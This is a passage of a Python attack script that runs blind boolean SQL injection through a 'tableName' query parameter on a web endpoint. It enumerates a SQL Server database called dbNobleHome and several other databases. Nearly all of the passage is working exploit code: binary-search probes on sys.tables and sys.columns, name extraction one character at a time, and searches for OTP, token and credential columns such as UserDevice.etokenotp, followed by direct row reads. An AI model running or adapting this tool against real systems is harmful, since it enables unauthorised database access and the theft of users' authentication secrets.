               'ascii_le': lambda pos, val, w=w: P_kw_objascii(w, pos, val),
               'cset': None,
               'verify': lambda nm, w=w: P_kw_tbl_verify(w, nm)}
        ok = extract_name(ex, ctx)
        if not ok:
            if len(state.get('err500', [])) > err0:
                s['fail'] = 'objname_agg_err'
                save_state()
                print('KW_OBJNAME_ERR %s' % w)
                continue
            return False
        if ex.get('done'):
            s['tbl'] = ex.get('name')
            s['tbl_verify'] = ex.get('verify')
            save_state()
            print('KW_TBL %s -> %r ok=%r' % (w, s['tbl'], s['tbl_verify']))
        elif ex.get('fail'):
            s['fail'] = ex['fail']
            save_state()
    return True


def phase_tblkw_scan():
    for w in TBLKW_WORDS:
        s = state['tblkw'].setdefault(w, {})
        if 'hit' in s:
            continue
        r = q(P_tblkw_tbl(w), 'TKW_' + short(w), s, 'hit')
        if r is None:
            return
        print('TBLKW_SCAN %s hit=%r' % (w, r))


def phase_tblkw_extract():
    for w in TBLKW_WORDS:
        s = state['tblkw'].get(w) or {}
        if not s.get('hit'):
            continue
        if s.get('tbl') or s.get('fail'):
            continue
        ex = s.get('ex') or new_ex()
        ex['charset'] = 'ascii'
        s['ex'] = ex
        save_state()
        err0 = len(state.get('err500', []))
        ctx = {'tag': 'TKWX',
               'len_le': lambda m, w=w: P_tbl_len_le(w, m),
               'ascii_le': lambda pos, val, w=w: P_tbl_ascii_le(w, pos, val),
               'cset': None,
               'verify': lambda nm: P_tbl_name(nm)}
        ok = extract_name(ex, ctx)
        if not ok:
            if len(state.get('err500', [])) > err0:
                s['fail'] = 'tblname_err'
                save_state()
                continue
            return False
        if ex.get('done'):
            s['tbl'] = ex.get('name')
            s['tbl_verify'] = ex.get('verify')
            save_state()
            print('TBLKW_TBL %s -> %r ok=%r' % (w, s['tbl'], s['tbl_verify']))
        elif ex.get('fail'):
            s['fail'] = ex['fail']
            save_state()
    return True


def tstate(tbl):
    t = state['tables'].setdefault(tbl, {})
    t.setdefault('colkw', {})
    return t


def phase_tables_read():
    # direct read + column count + credential colkw for tables discovered via tblkw
    tbls = []
    for w in TBLKW_WORDS:
        s = state['tblkw'].get(w) or {}
        if s.get('tbl') and s.get('tbl_verify') and s['tbl'] not in tbls:
            tbls.append(s['tbl'])
    for w in KW_WORDS:
        s = state['kw'].get(w) or {}
        if s.get('tbl') and s.get('tbl_verify') and s['tbl'] not in tbls:
            tbls.append(s['tbl'])
    for tbl in tbls:
        t = tstate(tbl)
        if 'direct' not in t:
            out = direct_read(tbl)
            t['direct'] = out
            save_state()
        # column count bisect
        cc = t.get('colc') or {'lo': 0, 'hi': 64, 'hi_ok': False, 'done': False}
        t['colc'] = cc
        save_state()
        oidp = "OBJECT_ID('dbNobleHome..[" + tbl.replace(']', ']]') + "]')"
        if not cc.get('done'):
            if not cc.get('hi_ok'):
                r = probe_bool("(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=" + oidp + ")<=%d" % cc['hi'], 'TC_H')
                if r is None:
                    return False
                if r:
                    cc['hi_ok'] = True
                else:
                    cc['hi'] = min(cc['hi'] * 2, 2048)
                save_state()
            while cc['lo'] < cc['hi']:
                mid = (cc['lo'] + cc['hi']) // 2
                r = probe_bool("(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=" + oidp + ")<=%d" % mid, 'TC_%d' % mid)
                if r is None:
                    return False
                if r:
                    cc['hi'] = mid
                else:
                    cc['lo'] = mid + 1
                save_state()
            cc['val'] = cc['lo']
            cc['done'] = True
            save_state()
            print('COLCOUNT %s = %s' % (tbl, cc['val']))
        # credential colkw 12 words
        for kw in COLKW:
            if kw in t['colkw']:
                continue
            r = q("(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=" + oidp + " AND LOWER(name) LIKE N'%" + kw + "%')>0",
                  'TCKW_' + short(tbl) + '_' + short(kw), t['colkw'], kw)
            if r is None:
                return False
    tstate_done = True
    return True


def phase_otherdb():
    for db in OTHER_DBS:
        d = state['otherdb'].setdefault(db, {})
        for w in ['otp', 'verification']:
            if w in d:
                continue
            r = q(P_otherdb(db, w), 'ODB_' + short(db) + '_' + w, d, w)
            if r is None:
                return
            print('ODB %s %s=%r' % (db, w, r))


TBL_BIZ = ['template', 'notify', 'sms', 'content', 'code', 'type', 'name', 'status', 'lang', 'channel', 'created', 'updated', 'oid', 'user', 'phone']


def P_tblb_like(tbl, w):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=OBJECT_ID('dbNobleHome..[" + tbl + "]') AND name LIKE N'%" + w + "%')>0"


def P_tblb_name(tbl, nm):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=OBJECT_ID('dbNobleHome..[" + tbl + "]') AND name=N'" + esc(nm) + "')>0"


def P_tblb_len_le(tbl, w, m):
    return "(SELECT LEN(MIN(name)) FROM dbNobleHome.sys.columns WHERE object_id=OBJECT_ID('dbNobleHome..[" + tbl + "]') AND name LIKE N'%" + w + "%')<=" + str(m)


def P_tblb_ascii_le(tbl, w, pos, val):
    return "(SELECT ASCII(SUBSTRING(MIN(name)," + str(pos) + ",1)) FROM dbNobleHome.sys.columns WHERE object_id=OBJECT_ID('dbNobleHome..[" + tbl + "]') AND name LIKE N'%" + w + "%')<=" + str(val)


def P_tblb_cset(tbl, w):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=OBJECT_ID('dbNobleHome..[" + tbl + "]') AND name LIKE N'%" + w + "%' AND name LIKE N'%[^a-z0-9_]%')>0"


def P_tblb_verify_w(tbl, w, nm):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=OBJECT_ID('dbNobleHome..[" + tbl + "]') AND name LIKE N'%" + w + "%' AND name=N'" + esc(nm) + "')>0"


def P_tblb_notnull(tbl, col):
    return "(SELECT COUNT(*) FROM dbNobleHome.dbo.[" + tbl + "] WHERE [" + col + "] IS NOT NULL)>0"


def phase_tbl_biz():
    tbl = 'bank_loan_template_notify'
    t = state['tables'].get(tbl)
    if not t or not (t.get('colc') or {}).get('done'):
        return True
    t.setdefault('biz', {}); t.setdefault('ex', {}); t.setdefault('verified', []); t.setdefault('notnull', {})
    if t.get('biz_done'):
        return True
    for w in TBL_BIZ:
        if w in t['biz']:
            continue
        r = q(P_tblb_like(tbl, w), 'TBB_' + short(w), t['biz'], w)
        if r is None:
            return False
        print('TBL_BIZ %s %s=%r' % (tbl, w, r))
    for w in TBL_BIZ:
        if not t['biz'].get(w):
            continue
        if (t['ex'].get(w) or {}).get('done'):
            continue
        ex = t['ex'].setdefault(w, new_ex())
        ex['charset'] = 'ascii'
        save_state()
        ctx = {'tag': 'TBX_' + short(w),
               'len_le': lambda m, w=w: P_tblb_len_le(tbl, w, m),
               'ascii_le': lambda pos, val, w=w: P_tblb_ascii_le(tbl, w, pos, val),
               'cset': lambda w=w: P_tblb_cset(tbl, w),
               'verify': lambda nm, w=w: P_tblb_verify_w(tbl, w, nm)}
        ok = extract_name(ex, ctx)
        if not ok:
            return False
        if ex.get('done'):
            print('TBL_EXTRACT %s %s -> %r ok=%r' % (tbl, w, ex.get('name'), ex.get('verify')))
            if ex.get('verify') and ex.get('name') not in t['verified']:
                t['verified'].append(ex['name'])
                save_state()
        elif ex.get('fail'):
            print('TBL_EX_FAIL %s %s' % (w, ex.get('fail')))
    for c in list(t['verified'])[:6]:
        if c in t['notnull']:
            continue
        r = q(P_tblb_notnull(tbl, c), 'TBNN_' + short(c), t['notnull'], c)
        if r is None:
            return False
        print('TBL_NOTNULL %s %s=%r' % (tbl, c, r))
    t['biz_done'] = True
    save_state()
    return True


# ---------- v7 (20932): OTP value row checks + device candidate quick verify ----------
def phase_otp_row():
    r = state.setdefault('otp_row', {})
    if r.get('done'):
        return
    if 'notnull' not in r:
        r['notnull'] = q("(SELECT COUNT(*) FROM dbNobleHome.dbo.[UserDevice] WHERE etokenotp IS NOT NULL)>0",
                         'OTPNN', r, 'notnull')
    if r.get('notnull') and 'len_gt0' not in r:
        r['len_gt0'] = q("(SELECT COUNT(*) FROM dbNobleHome.dbo.[UserDevice] WHERE etokenotp IS NOT NULL AND LEN(CAST(etokenotp AS nvarchar(64)))>0)>0",
                         'OTPLEN', r, 'len_gt0')
    did = state.get('dbid')
    if did and 'user_row' not in r:
        r['user_row'] = q("(SELECT COUNT(*) FROM dbNobleHome.dbo.[UserDevice] WHERE CAST(userid AS nvarchar(36))=N'" + did + "')>0",
                          'OTPUSR', r, 'user_row')
    if did and r.get('user_row') and 'user_otp' not in r:
        r['user_otp'] = q("(SELECT COUNT(*) FROM dbNobleHome.dbo.[UserDevice] WHERE CAST(userid AS nvarchar(36))=N'" + did + "' AND etokenotp IS NOT NULL)>0",
                          'OTPUSR2', r, 'user_otp')
    r['done'] = True
    save_state()
    print('OTP_ROW ' + json.dumps(r, ensure_ascii=False))


def phase_ud_quick():
    t = state['tables'].setdefault('UserDevice', {})
    ex = t.setdefault('ex', {})
    e = ex.get('device') or {}
    if e.get('done') or e.get('fail'):
        return
    ln = (e.get('len') or {})
    if ln.get('done') and ln.get('val') == 10 and (e.get('prefix') or '') == 'deviceN':
        c = state.setdefault('ud_quick', {})
        if 'devicename' not in c:
            c['devicename'] = q(P_ud_verify_w('device', 'devicename'), 'UDQDN', c, 'devicename')
        if c.get('devicename'):
            e['name'] = 'devicename'
            e['verify'] = True
            e['done'] = True
            if 'devicename' not in t.setdefault('verified', []):
                t['verified'].append('devicename')
            save_state()
            print('UD_QUICK device=devicename OK')


# ---------- intent 21116: 4-DB otp column host table localization ----------
OCH_DBS = [d for d in OTHER_DBS if (state.get('otherdb', {}).get(d) or {}).get('otp')]
OCH_CANDS = ['user_otp', 'userotp', 'otp_code', 'otpcode', 'user_otp_code', 'otp_verify',
             'userdevice', 'user_device', 'otp_codes', 'user_otps']
OCH_COLKW = COLKW
OCH_CANDS2 = ['inv_order_room_otp', 'inv_order_room_log', 'inv_order_room_map', 'inv_order_room_key', 'inv_order_otp_codes', 'inv_otp_verify_code', 'inv_user_otp_verify', 'inv_user_otp_tokens', 'inv_user_otp_record', 'inv_otp_code_tokens', 'inv_otp_code_record', 'inv_otp_reset_token', 'inv_otp_reset_codes', 'inv_otp_confirm_code', 'inv_order_otp_token', 'inv_bank_otp_verify']
OCH_BIZ = ['otp', 'code', 'user', 'userid', 'expire', 'created', 'updated', 'status', 'phone',
           'email', 'secret', 'token', 'channel', 'sender']


def _och_short(db):
    return re.sub(r'[^A-Za-z0-9]', '', db)[-8:]


def P_oc_cand(db, nm):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.tables WHERE name=N'" + esc(nm) + "')>0"


def P_oc_oid_le(db, mid):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.columns WHERE LOWER(name) LIKE N'%otp%' AND object_id<=" + str(mid) + ")>0"


def P_oc_tbl_member(db, oid):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.tables WHERE object_id=" + str(oid) + ")>0"


def P_oc_allobj(db, oid):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.all_objects WHERE object_id=" + str(oid) + ")>0"


def P_oc_len_le(db, oid, m):
    return "(SELECT LEN(name) FROM [" + db + "].sys.tables WHERE object_id=" + str(oid) + ")<=%d" % m


def P_oc_ascii_le(db, oid, pos, val):
    return "(SELECT ASCII(SUBSTRING(name,%d,1)) FROM [%s].sys.tables WHERE object_id=%d)<=%d" % (pos, db, oid, val)


def P_oc_cset(db, oid):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.tables WHERE object_id=" + str(oid) + " AND name LIKE N'%[^a-z0-9_]%')>0"


def P_oc_name_ver(db, oid, nm):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.tables WHERE object_id=" + str(oid) + " AND name=N'" + esc(nm) + "')>0"


def P_oc_colcnt_gt(db, oid, m):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.columns WHERE object_id=" + str(oid) + ")>%d" % m


def P_oc_colkw(db, oid, w):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.columns WHERE object_id=" + str(oid) + " AND LOWER(name) LIKE N'%" + w + "%')>0"


def P_oc_biz_len_le(db, oid, w, m):
    return "(SELECT LEN(MIN(name)) FROM [" + db + "].sys.columns WHERE object_id=" + str(oid) + " AND LOWER(name) LIKE N'%" + w + "%')<=%d" % m


def P_oc_biz_ascii_le(db, oid, w, pos, val):
    return "(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM [%s].sys.columns WHERE object_id=%d AND LOWER(name) LIKE N'%%%s%%')<=%d" % (pos, db, oid, w, val)


def P_oc_biz_cset(db, oid, w):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.columns WHERE object_id=" + str(oid) + " AND LOWER(name) LIKE N'%" + w + "%' AND name LIKE N'%[^a-z0-9_]%')>0"


def P_oc_biz_ver(db, oid, w, nm):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.columns WHERE object_id=" + str(oid) + " AND LOWER(name) LIKE N'%" + w + "%' AND name=N'" + esc(nm) + "')>0"


def direct_read_db(db, tbl):
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=OCHDR n=%d t=%d' % (N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    N += 1
    tf = '[' + db + '].dbo.[' + tbl.replace(']', ']]') + ']'
    qs = 'tableName=' + urllib.parse.quote(tf, safe='') + '&offSet=0&pageSize=5'
    r = curl_get(BASE + '?' + qs, access)
    st = r['http']
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc, rows = _parse(txt)
    rowkeys = sorted(rows[0].keys()) if rows and isinstance(rows[0], dict) else []
    out = {'http': st, 'len': len(bb), 'md5': hashlib.md5(bb).hexdigest()[:10], 'rt': rt, 'sc': sc,
           'nrows': (len(rows) if isinstance(rows, list) else None), 'rowkeys': rowkeys}
    print('OCH_DREAD %s.%s %s' % (db, tbl, json.dumps(out, ensure_ascii=False)))
    sys.stdout.flush()
    time.sleep(2.0)
    return out


def phase_otp_hosts():
    oh = state.setdefault('otp_hosts', {})
    for db in OCH_DBS:
        d = oh.setdefault(db, {})
        if d.get('done'):
            continue
        # 1) candidate table-name quick checks
        if not d.get('cand_done'):
            cs = d.setdefault('cands', {})
            for c in OCH_CANDS:
                if c in cs:
                    continue
                r = q(P_oc_cand(db, c), 'OCC_' + _och_short(db) + '_' + short(c), cs, c)
                if r is None:
                    print('OCH_CAND_ERR %s %s' % (db, c))
                    continue
                print('OCH_CAND %s %s=%r' % (db, c, r))
                if r:
                    d['tbl'] = c
                    d['tbl_verify'] = True
                    d['oid'] = {'lo': 0, 'hi': 0, 'hi_ok': True, 'val': None, 'done': True, 'from': 'cand'}
                    d['cand_done'] = True
                    save_state()
                    break
            if not d.get('tbl'):
                d['cand_done'] = True
                save_state()
        # 2) object_id upper-bound binary search on sys.columns(%otp%)
        O = d.setdefault('oid', {'lo': 0, 'hi': 2147483647, 'hi_ok': False, 'val': None, 'done': False})
        if not O.get('done'):
            if not O.get('hi_ok'):
                r = q(P_oc_oid_le(db, O['hi']), 'OCO_' + _och_short(db) + 'H', O, 'hi_ok')
                if r is None:
                    O['fail'] = 'no_otp_col'
                    save_state()
                    continue
            lo, hi = O['lo'], O['hi']
            while lo < hi:
                mid = (lo + hi) // 2
                r = probe_bool(P_oc_oid_le(db, mid), 'OCO_' + _och_short(db) + '_' + str(mid))
                if r is None:
                    O['lo'] = lo
                    O['hi'] = hi
                    save_state()
                    return
                if r:
                    hi = mid
                else:
                    lo = mid + 1
                O['lo'] = lo
                O['hi'] = hi
                save_state()
            O['val'] = lo
            O['done'] = True
            save_state()
            print('OCH_OID %s=%d' % (db, lo))
        oid = O.get('val')
        if oid is None:
            continue
        # 3) table membership
        memb = d.setdefault('member', {})
        if 'is_tbl' not in memb:
            r = q(P_oc_tbl_member(db, oid), 'OCM_' + _och_short(db), memb, 'is_tbl')
            if r is None:
                print('OCH_MEMBER_ERR %s' % db)
                continue
            print('OCH_MEMBER %s oid=%s is_tbl=%r' % (db, oid, r))
        if not memb.get('is_tbl'):
            if 'is_obj' not in memb:
                r = q(P_oc_allobj(db, oid), 'OCA_' + _och_short(db), memb, 'is_obj')
                if r is None:
                    continue
            d['done'] = True
            d['note'] = 'non_table_host'
            save_state()
            print('OCH_NONTABLE %s oid=%s' % (db, oid))
            continue
        # 3b) candidate quick-verify using known prefix/length
        if not d.get('tbl'):
            ex0 = d.get('ex') or {}
            L0 = ex0.get('len') or {}
            if L0.get('done') and ex0.get('prefix'):
                cs2 = d.setdefault('cands2', {})
                for c in OCH_CANDS2:
                    if len(c) != (L0.get('val') or 0):
                        continue
                    if c in cs2:
                        continue
                    r = q("(SELECT COUNT(*) FROM [" + db + "].sys.tables WHERE object_id=" + str(oid) + " AND name=N'" + esc(c) + "')>0", 'OCC2_' + _och_short(db) + '_' + short(c), cs2, c)
                    if r is None:
                        continue
                    print('OCH_CAND2 %s %s=%r' % (db, c, r))
                    if r:
                        d['tbl'] = c
                        d['tbl_verify'] = True
                        ex0.update({'done': True, 'name': c, 'verify': True, 'pos': len(c), 'prefix': c})
                        d['ex'] = ex0
                        save_state()
                        break
                if not d.get('tbl'):
                    d['cand2_done'] = True
                    save_state()
        # 4) table name extraction via sys.tables object_id
        if not d.get('tbl'):
            ex = d.get('ex') or new_ex()
            ex['charset'] = 'ascii'
            d['ex'] = ex
            save_state()
            err0 = len(state.get('err500', []))
            ctx = {'tag': 'OCHN' + _och_short(db),
                   'len_le': lambda m, db=db, oid=oid: P_oc_len_le(db, oid, m),
                   'ascii_le': lambda pos, val, db=db, oid=oid: P_oc_ascii_le(db, oid, pos, val),
                   'cset': lambda db=db, oid=oid: P_oc_cset(db, oid),
                   'verify': lambda nm, db=db, oid=oid: P_oc_name_ver(db, oid, nm)}
            ok = extract_name(ex, ctx)
            if not ok:
                if len(state.get('err500', [])) > err0:
                    d['namefail'] = 'err'
                    save_state()
                return
            if ex.get('done'):
                d['tbl'] = ex.get('name')
                d['tbl_verify'] = ex.get('verify')
                save_state()
                print('OCH_TBL %s oid=%s name=%r verify=%r' % (db, oid, d['tbl'], d['tbl_verify']))
            elif ex.get('fail'):
                d['namefail'] = ex['fail']
                save_state()
                continue
            else:
                return
        if not d.get('tbl'):
            continue
        # 5) direct read
        if 'direct' not in d:
            d['direct'] = direct_read_db(db, d['tbl'])
            save_state()
        print('OCH_DREAD_DONE %s %s' % (db, json.dumps(d['direct'], ensure_ascii=False)))
        # 6) column count binary 0..64
        CC = d.setdefault('colc', {'lo': 0, 'hi': 64, 'hi_ok': False, 'val': None, 'done': False})
        if not CC.get('done'):
            if not CC.get('hi_ok'):
                r = q(P_oc_colcnt_gt(db, oid, CC['hi']), 'OCCC_' + _och_short(db) + 'H', CC, 'hi_ok')
                if r is None:
                    CC['hi_ok'] = True
                    CC['hi'] = 64
                    save_state()
                elif r:
                    CC['hi_ok'] = True
                    CC['hi'] = min(CC['hi'] * 2, 1024)
                    save_state()
            lo, hi = CC['lo'], CC['hi']
            while lo < hi:
                mid = (lo + hi) // 2
                r = probe_bool(P_oc_colcnt_gt(db, oid, mid), 'OCCC_' + _och_short(db) + '_' + str(mid))
                if r is None:
                    CC['lo'] = lo
                    CC['hi'] = hi
                    save_state()
                    return
                if r:
                    lo = mid + 1
                else:
                    hi = mid
                CC['lo'] = lo
                CC['hi'] = hi
                save_state()
            CC['val'] = lo
            CC['done'] = True
            save_state()
            print('OCH_COLC %s=%d' % (db, lo))
        # 7) colkw 12 words
        ck = d.setdefault('colkw', {})
        for w in OCH_COLKW:
            if w in ck:
                continue
            r = q(P_oc_colkw(db, oid, w), 'OCK_' + _och_short(db) + '_' + short(w), ck, w)
            if r is None:
                continue
            print('OCH_COLKW %s %s=%r' % (db, w, r))
        # 8) business column words (reuse colkw results for overlaps)
        bz = d.setdefault('biz', {})
        for w in OCH_BIZ:
            if w in bz:
                continue
            if w in OCH_COLKW and w in ck and ck.get(w) is not None:
                bz[w] = ck.get(w)
                save_state()
                continue
            r = q(P_oc_colkw(db, oid, w), 'OCB_' + _och_short(db) + '_' + short(w), bz, w)
            if r is None:
                continue
            print('OCH_BIZ %s %s=%r' % (db, w, r))
        # 9) extract hit business column names
        bx = d.setdefault('bizex', {})
        for w in OCH_BIZ:
            if not bz.get(w):
                continue
            s = bx.setdefault(w, {})
            if s.get('name') or s.get('fail'):
                continue
            ex = s.get('ex') or new_ex()
            ex['charset'] = 'alnum'
            s['ex'] = ex
            save_state()
            err0 = len(state.get('err500', []))
            ctx = {'tag': 'OCHB' + _och_short(db) + short(w),
                   'len_le': lambda m, db=db, oid=oid, w=w: P_oc_biz_len_le(db, oid, w, m),
                   'ascii_le': lambda pos, val, db=db, oid=oid, w=w: P_oc_biz_ascii_le(db, oid, w, pos, val),
                   'cset': lambda db=db, oid=oid, w=w: P_oc_biz_cset(db, oid, w),
                   'verify': lambda nm, db=db, oid=oid, w=w: P_oc_biz_ver(db, oid, w, nm)}
            ok = extract_name(ex, ctx)
            if not ok:
                if len(state.get('err500', [])) > err0:
                    s['fail'] = 'err'
                    save_state()
                return
            if ex.get('done'):
                s['name'] = ex.get('name') or ex.get('prefix')
                s['verify'] = ex.get('verify')
                save_state()
                print('OCH_BIZCOL %s %s -> %r ok=%r' % (db, w, s['name'], s['verify']))
            elif ex.get('fail'):
                s['fail'] = ex['fail']
                save_state()
        # mark done when all colkw/biz bits collected (structure recorded; extra col extraction optional)
        if all(w in ck for w in OCH_COLKW) and all(w in bz for w in OCH_BIZ):
            d['done'] = True
            save_state()
            print('OCH_DONE %s tbl=%r' % (db, d.get('tbl')))


def _och_summary():
    out = {}
    for db, d in (state.get('otp_hosts') or {}).items():
        out[db] = {
            'cand_hits': [c for c, v in (d.get('cands') or {}).items() if v],
            'oid': (d.get('oid') or {}).get('val'),
            'oid_done': (d.get('oid') or {}).get('done'),
            'member': d.get('member'),
            'tbl': d.get('tbl'),
            'tbl_verify': d.get('tbl_verify'),
            'name_pos': ((d.get('ex') or {}).get('pos')),
            'name_prefix': ((d.get('ex') or {}).get('prefix')),
            'direct': d.get('direct'),
            'colc': (d.get('colc') or {}).get('val'),
            'colkw_hits': [w for w, v in (d.get('colkw') or {}).items() if v],
            'biz_hits': [w for w, v in (d.get('biz') or {}).items() if v],
            'biz_cols': {w: {'name': (s or {}).get('name'), 'verify': (s or {}).get('verify'),
                             'pos': ((s or {}).get('ex') or {}).get('pos'),
                             'prefix': ((s or {}).get('ex') or {}).get('prefix')} for w, s in (d.get('bizex') or {}).items()},
            'done': d.get('done'),
            'note': d.get('note'),
            'namefail': d.get('namefail'),
        }
    return {'otp_hosts': out, 'err500': len(state.get('err500', []))}


def main():
    phase_gate()
    phase_otp_hosts()
    phase_otp_row()
    CAPS['soft'] = int(os.environ.get('UD_CAP', '0')) or None
    try:
        phase_ud_quick()
        phase_ud_cols()
    except SoftCap:
        state['ud_paused'] = True
        save_state()
        print('UD_PAUSED n=%d' % N)
    CAPS['soft'] = None
    phase_lw_scan()
    phase_kw_scan()
    phase_tblkw_scan()
    phase_otherdb()
    # extraction (priority: lw cols -> kw host tables -> tblkw tables)
    phase_lw_extract()
    phase_tables_read()
    ok = phase_kw_extract()
    if ok is not False:
        phase_tbl_biz()
        phase_tblkw_extract()


try:
    main()
except StopRun as e:
    print('STOPRUN ' + e.reason)

print('OCH_SUMMARY ' + json.dumps(_och_summary(), ensure_ascii=False))
print('SUMMARY ' + json.dumps({
    'run_seq': RUN_SEQ, 'probes': N, 'sec': int(time.time() - T0),
    'gate': state.get('gate'), 'lw_verified': state['lw'].get('verified'),
    'lw_done': state['lw'].get('done'), 'lw_queue': state['lw'].get('queue'),
    'kw_hits': [w for w in KW_WORDS if (state['kw'].get(w) or {}).get('hit')],
    'kw_tbls': {w: (state['kw'].get(w) or {}).get('tbl') for w in KW_WORDS if (state['kw'].get(w) or {}).get('tbl')},
    'tblkw_hits': [w for w in TBLKW_WORDS if (state['tblkw'].get(w) or {}).get('hit')],
    'tblkw_tbls': {w: (state['tblkw'].get(w) or {}).get('tbl') for w in TBLKW_WORDS if (state['tblkw'].get(w) or {}).get('tbl')},
    'tables': {k: {'direct': v.get('direct'), 'colc': v.get('colc'), 'colkw_hits': [x for x, y in (v.get('colkw') or {}).items() if y]} for k, v in state['tables'].items()},
    'ud_extra': {k: {'rowkeys': v.get('rowkeys'), 'colc': v.get('colc'), 'biz_hits': [x for x, y in (v.get('biz') or {}).items() if y], 'cand_hits': [x for x, y in (v.get('cand') or {}).items() if y], 'verified': v.get('verified'), 'notnull': v.get('notnull'), 'ex': {x: {'name': (y or {}).get('name'), 'verify': (y or {}).get('verify'), 'done': (y or {}).get('done'), 'pos': (y or {}).get('pos'), 'prefix': (y or {}).get('prefix')} for x, y in (v.get('ex') or {}).items()}} for k, v in state['tables'].items() if k == 'UserDevice'},
    'otp_row': state.get('otp_row'),
    'ud_quick': state.get('ud_quick'),
    'ud_paused': state.get('ud_paused'),
    'otherdb': state.get('otherdb'),
    'err500': len(state.get('err500', []))
}, ensure_ascii=False))
print('ALL_DONE=True')
print('DONE')
